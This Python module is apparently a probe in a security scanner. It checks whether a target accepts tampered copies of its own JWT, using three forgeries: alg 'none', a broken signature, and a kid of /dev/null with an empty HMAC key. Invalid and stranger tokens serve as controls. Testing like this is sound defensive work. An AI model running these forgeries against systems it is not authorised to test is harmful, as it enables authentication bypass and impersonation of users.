"""JWT tampering: a forged copy of the target's own token is accepted like the real one.

The check takes the first JWT in the target's credentials or request and sends three
forgeries of it: no algorithm, a broken signature, and a key id that points at an
empty file. Before that it sends an invalid token and a well-formed token for another
user. If either is answered like the real token, the reply does not depend on the
token, and nothing can be judged. A forgery is accepted when its reply matches the
real token's reply. Findings name the forgery, never a token.
"""

from __future__ import annotations

import base64
import binascii
import difflib
import hashlib
import hmac
import json
import re
from collections.abc import Callable
from dataclasses import replace
from pathlib import Path

from argus.adapters import ORACLES, EngineHit
from argus.config import Target, resolve_secret
from argus.errors import CliError, ProbeError
from argus.scope import ScopeHost

_JWT = re.compile(r"eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*")
_PLANT_PAYLOAD = "ada"
_NEUTRAL = "aa"
_INVALID = "argus.invalid.token"
_SIMILAR = 0.9
_COMPARED = 4000
_NO_SEED = "no JWT in the target's auth, headers, query, body or url to tamper with"
_TOKEN_IGNORED = "the reply does not depend on the token, so a forged token could not be judged"

Send = Callable[[Target], str]


def _paired_jwt(
    target: Target,
    scope: tuple[ScopeHost, ...],
    root: Path,
) -> tuple[list[EngineHit], str, str]:
    from argus.probes import _send

    try:
        planted = _send(target, _PLANT_PAYLOAD, scope, root)
        evidence = ORACLES["auth.jwt_oauth_session"](_PLANT_PAYLOAD, planted, target)
        if evidence is not None:
            return [EngineHit("argus-jwt", _PLANT_PAYLOAD, planted, evidence)], "", ""
        seed = _seed(target)
        if seed is None:
            return [], "", _NO_SEED
        return _tamper(seed, lambda sent: _send(sent, _NEUTRAL, scope, root), target)
    except ProbeError as exc:
        return [], str(exc), ""


def _tamper(seed: str, send: Send, target: Target) -> tuple[list[EngineHit], str, str]:
    original = send(_with_token(target, seed, seed))
    invalid = send(_with_token(target, seed, _INVALID))
    stranger = send(_with_token(target, seed, _stranger(seed)))
    if _similar(invalid, original) or _similar(stranger, original):
        return [], "", _TOKEN_IGNORED
    for label, forged in _forgeries(seed):
        reply = send(_with_token(target, seed, forged))
        if _similar(reply, original):
            evidence = (
                f"accepted a copy of the target's token with {label}, "
                "and answers an invalid token differently"
            )
            return [EngineHit("argus-jwt", label, reply, evidence)], "", ""
    return [], "", ""


def _seed(target: Target) -> str | None:
    """The first JWT in the target's credentials or request."""
    texts = [*target.headers.values(), *target.query.values()]
    texts += [target.request_template or "", target.url or ""]
    if target.auth is not None:
        try:
            texts.insert(0, resolve_secret(target.auth.secret_ref))
        except CliError:
            pass
    for text in texts:
        found = _JWT.search(text)
        if found is not None:
            return found.group(0)
    return None


def _with_token(target: Target, seed: str, token: str) -> Target:
    """The target with every copy of the seed replaced. An auth secret becomes a header."""
    headers = {name: value.replace(seed, token) for name, value in target.headers.items()}
    auth = target.auth
    if auth is not None:
        try:
            secret = resolve_secret(auth.secret_ref)
        except CliError:
            secret = ""
        if seed in secret:
            prefix = f"{auth.scheme} " if auth.scheme else ""
            headers[auth.header] = prefix + secret.replace(seed, token)
            auth = None
    return replace(
        target,
        url=target.url.replace(seed, token) if target.url else target.url,
        query={name: value.replace(seed, token) for name, value in target.query.items()},
        request_template=(
            target.request_template.replace(seed, token) if target.request_template else None
        ),
        headers=headers,
        auth=auth,
    )


def _b64(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def _header(seed: str) -> dict[str, object] | None:
    head = seed.split(".")[0]
    try:
        loaded: object = json.loads(base64.urlsafe_b64decode(head + "=" * (-len(head) % 4)))
    except (ValueError, binascii.Error):
        return None
    return loaded if isinstance(loaded, dict) else None


def _encode(header: dict[str, object]) -> str:
    return _b64(json.dumps(header, separators=(",", ":")).encode())


def _forgeries(seed: str) -> list[tuple[str, str]]:
    """Each forgery keeps the token's claims and breaks how it is signed."""
    header = _header(seed)
    if header is None:
        return []
    head, body, signature = seed.split(".")
    unsigned = _encode({**header, "alg": "none"})
    broken = signature[:-1] + ("A" if not signature.endswith("A") else "B")
    keyless = _encode({**header, "alg": "HS256", "kid": "/dev/null"})
    keyless_signature = hmac.new(b"", f"{keyless}.{body}".encode(), hashlib.sha256).digest()
    return [
        ("alg none and no signature", f"{unsigned}.{body}."),
        ("a broken signature", f"{head}.{body}.{broken}"),
        ("kid /dev/null and an empty key", f"{keyless}.{body}.{_b64(keyless_signature)}"),
    ]


def _stranger(seed: str) -> str:
    """A well-formed token for a user that does not exist, with a made-up signature."""
    head = seed.split(".")[0]
    claims = {"sub": "argus-stranger", "email": "argus-stranger@argus.invalid", "role": "user"}
    return f"{head}.{_b64(json.dumps(claims).encode())}.{_b64(b'argus-not-a-signature')}"


def _similar(left: str, right: str) -> bool:
    if left == right:
        return True
    ratio = difflib.SequenceMatcher(None, left[:_COMPARED], right[:_COMPARED]).ratio()
    return ratio >= _SIMILAR
